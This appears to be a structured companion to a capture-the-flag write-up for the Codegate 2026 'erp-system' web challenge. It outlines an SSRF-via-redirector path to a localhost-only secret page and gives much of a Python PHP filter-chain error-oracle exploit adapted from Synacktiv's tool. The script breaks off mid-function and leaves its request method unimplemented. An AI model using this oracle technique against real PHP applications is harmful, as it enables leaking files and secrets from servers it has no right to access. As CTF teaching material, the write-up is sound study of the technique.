# web/erp-system

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-48287DC48A640CF6`
> Repository: CloudTronUSA/codegate2026-writeups
> Original path: web/erp-system.md
> Source: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/web/erp-system.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

The attachment gives three pieces that fit together directly: db/initdb.d/init.sql gives a working low-privilege login app/src/hash.php gives an SSRF plus attacker-controlled outer PHP filter chain app/src/secret.php gives the real secret read, but only from 127.0.0.1 The solve path is: 1. Log in with the seeded user from init.sql. 2. Use hash.php to fetch a public redirector URL. 3. Make that redirector send the request to 127.0.0.1/secret.php. 4. Pass a valid inner filter so secret.php actually reads /secret/secret_. 5. Use the outer filter chain in hash.php as a PFCOE-style oracle. 6. Recover one byte per secret_ file and join them into the flag.

## Concept

The attachment gives three pieces that fit together directly: db/initdb.d/init.sql gives a working low-privilege login app/src/hash.php gives an SSRF plus attacker-controlled outer PHP filter chain app/src/secret.php gives the real secret read, but only from 127.0.0.1 The solve path is: 1. Log in with the seeded user from init.sql. 2. Use hash.php to fetch a public redirector URL. 3. Make that redirector send the request to 127.0.0.1/secret.php. 4. Pass a valid inner filter so secret.php actually reads /secret/secret_. 5. Use the outer filter chain in hash.php as a PFCOE-style oracle. 6. Recover one byte per secret_ file and join them into the flag.

## Objective

Reproduce the documented solution for web/erp-system and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Final Solve
- Final Solve (command 2)

## Tools

python, file, radare2

## Phases

### exploitation: Final Solve

run:

```python
#!/usr/bin/env python3
import argparse
import base64
import sys
import time

import requests

class BruteforceError(Exception):
    pass

class Bruteforcer:
    # Adapted from Synacktiv's php_filter_chains_oracle_exploit, trimmed for this challenge.
    BLOW_UP_UTF32 = "convert.iconv.L1.UCS-4"
    BLOW_UP_INFINITY = "|".join([BLOW_UP_UTF32] * 15)
    HEADER = "convert.base64-encode"
    R4 = "convert.iconv.UCS-4LE.UCS-4"
    R2 = "convert.iconv.CSUNICODE.UCS-2BE"
    ROT1 = "convert.iconv.437.CP930"
    BE = "convert.quoted-printable-encode|convert.iconv..UTF7|convert.base64-decode|convert.base64-encode"
    FLIP = "convert.iconv.CSUNICODE.CSUNICODE|convert.iconv.UCS-4LE.UCS-4|convert.base64-decode|convert.base64-encode"
    FLIP_WARNING_FRIENDLY = (
        "convert.quoted-printable-encode|convert.quoted-printable-encode|"
        "convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|"
        "convert.iconv.CSUNICODE.CSUNICODE|convert.iconv.UCS-4LE.UCS-4|convert.base64-decode|convert.base64-encode"
    )

    def __init__(self, offset: int) -> None:
        self.offset = offset

    def send(self, filters: str) -> bool:
        raise NotImplementedError

    def get_nth(self, n: int) -> str:
        out = []
        chunk = n // 2
        if chunk % 2 == 1:
            out.append(self.R4)
        out.extend([self.FLIP, self.R4] * int(chunk // 2))
        if (n % 2 == 1) ^ (chunk % 2 == 1):
            out.append(self.R2)
        return "|".join(out)

    def find_letter(self, prefix: str) -> str:
        if not self.send(f"{prefix}|dechunk|{self.BLOW_UP_INFINITY}"):
            if not self.send(f"{prefix}|{self.ROT1}|dechunk|{self.BLOW_UP_INFINITY}"):
                for n in range(5):
                    if self.send(
                        f"{prefix}|"
                        + f"{self.ROT1}|{self.BE}|" * (n + 1)
                        + f"{self.ROT1}|dechunk|{self.BLOW_UP_INFINITY}"
                    ):
                        return "edcba"[n]
                return False
            elif not self.send(
                f"{prefix}|string.tolower|{self.ROT1}|dechunk|{self.BLOW_UP_INFINITY}"
            ):
                for n in range(5):
                    if self.send(
                        f"{prefix}|string.tolower|"
                        + f"{self.ROT1}|{self.BE}|" * (n + 1)
                        + f"{self.ROT1}|dechunk|{self.BLOW_UP_INFINITY}"
                    ):
                        return "EDCBA"[n]
                return False
            elif not self.send(
                f"{prefix}|convert.iconv.CSISO5427CYRILLIC.855|dechunk|{self.BLOW_UP_INFINITY}"
            ):
                return "*"
            elif not self.send(
                f"{prefix}|convert.iconv.CP1390.CSIBM932|dechunk|{self.BLOW_UP_INFINITY}"
            ):
                return "f"
            elif not self.send(
                f"{prefix}|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{self.BLOW_UP_INFINITY}"
            ):
                return "F"
            return False
        elif not self.send(f"{prefix}|string.rot13|dechunk|{self.BLOW_UP_INFINITY}"):
            if not self.send(
                f"{prefix}|string.rot13|{self.ROT1}|dechunk|{self.BLOW_UP_INFINITY}"
            ):
                for n in range(5):
                    if self.send(
                        f"{prefix}|string.rot13|"
                        + f"{self.ROT1}|{self.BE}|" * (n + 1)
                        + f"{self.ROT1}|dechunk|{self.BLOW_UP_INFINITY}"
                    ):
                        return "rqpon"[n]
                return False
            elif not self.send(
                f"{prefix}|string.rot13|string.tolower|{self.ROT1}|dechunk|{self.BLOW_UP_INFINITY}"
            ):
                for n in range(5):
                    if self.send(
                        f"{prefix}|string.rot13|string.tolower|"
                        + f"{self.ROT1}|{self.BE}|" * (n + 1)
                        + f"{self.ROT1}|dechunk|{self.BLOW_UP_INFINITY}"
                    ):
                        return "RQPON"[n]
                return False
            elif not self.send(
                f"{prefix}|string.rot13|convert.iconv.CP1390.CSIBM932|dechunk|{self.BLOW_UP_INFINITY}"
            ):
                return "s"
            elif not self.send(
                f"{prefix}|string.rot13|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{self.BLOW_UP_INFINITY}"
            ):
                return "S"
            return False
        elif not self.send(
            f"{prefix}|{self.ROT1}|string.rot13|dechunk|{self.BLOW_UP_INFINITY}"
        ):
            if not self.send(
                f"{prefix}|convert.iconv.UTF8.IBM1140|string.rot13|dechunk|{self.BLOW_UP_INFINITY}"
            ):
                return "+"
            elif self.send(
                f"{prefix}|{self.ROT1}|string.rot13|{self.BE}|{self.ROT1}|dechunk|{self.BLOW_UP_INFINITY}"
            ):
```

### exploitation: Final Solve (command 2)

run:

```bash
python3 ./solve.py
```

## Source

- Repository: `CloudTronUSA/codegate2026-writeups`
- Path: `web/erp-system.md`
- Commit: `03a808133c21b217d4b56d02616ff70ae5d966ab`
- URL: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/web/erp-system.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
